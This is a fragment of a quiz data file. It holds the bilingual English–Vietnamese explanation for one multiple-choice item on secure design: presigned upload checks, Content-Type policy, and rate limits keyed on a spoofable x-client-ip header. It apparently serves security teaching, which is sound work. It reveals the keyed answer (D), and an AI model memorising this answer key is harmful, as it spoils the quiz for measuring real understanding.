            "explanation": "D is right: severe design flaws routinely appear mid-project when new features or cross-feature interactions cross trust boundaries (as seen in Facebook's 2018 'View As' token leak across three interacting features, and in a real student project's presigned R2 upload / complete flow caught and reproduced safely in a local lab before any production exploitation). Every upload path must enforce the same server-side safe Content-Type policy and verify key ownership before enqueueing or deleting objects. Likewise, x-client-ip sits on the untrusted side of the boundary — an attacker simply sends a fresh x-client-ip header on every request to bypass DoS rate limiting! Key authenticated routes by verified actor.userId (after token verification, or use a trusted proxy IP for unauthenticated routes). C is the most tempting trap for students because HTML accept attributes and JS button cooldowns look neat in a demo, yet curl ignores both completely. A treats threat modelling as a one-time PDF ritual and trusts spoofable client headers. B is wrong on both counts: hashing a spoofed header still changes every time the attacker changes the header, and browsers execute uploaded HTML/SVG served with active Content-Type headers from the media bucket.|||D đúng: những lỗi thiết kế đau nhất thường nảy sinh giữa chừng khi thêm tính năng mới hoặc điểm giao giữa nhiều tính năng qua ranh giới tin cậy (như sự cố rò access token từ tính năng 'View As' năm 2018 của Facebook khi 3 tính năng giao nhau, hay lỗi presigned upload R2 và tuyến complete trong một dự án sinh viên thật được phát hiện và tái hiện an toàn trong lab trước khi có khai thác trên production). Mọi đường tải lên phải đi qua cùng một chốt ép Content-Type an toàn và kiểm chủ sở hữu key ở server trước khi ghi hàng chờ hoặc xoá object. Tương tự, header x-client-ip nằm ở phía không đáng tin của ranh giới — kẻ xấu chỉ việc đổi x-client-ip ở mỗi request là lọt qua bộ đếm chống Từ chối dịch vụ (D)! Phải tính rate limit ở route đã đăng nhập theo actor.userId đã xác thực (sau khi kiểm token, hoặc dùng IP từ reverse proxy tin cậy cho route công khai). C là bẫy sinh viên hay chọn nhất vì thuộc tính accept của HTML và setTimeout khoá nút nhìn mượt khi demo nhưng gọi bằng curl sẽ bỏ qua hoàn toàn. A biến mô hình hoá mối đe doạ thành tệp PDF làm một lần rồi cất tủ và tin header client tự khai. B sai cả hai vế: băm một header bị giả mạo vẫn ra chuỗi mới mỗi lần kẻ xấu đổi header, và trình duyệt sẽ chạy mã trong tệp HTML/SVG khi bucket media trả về đúng Content-Type chủ động đó."
          }
        ]
      },
    },
  ],
};
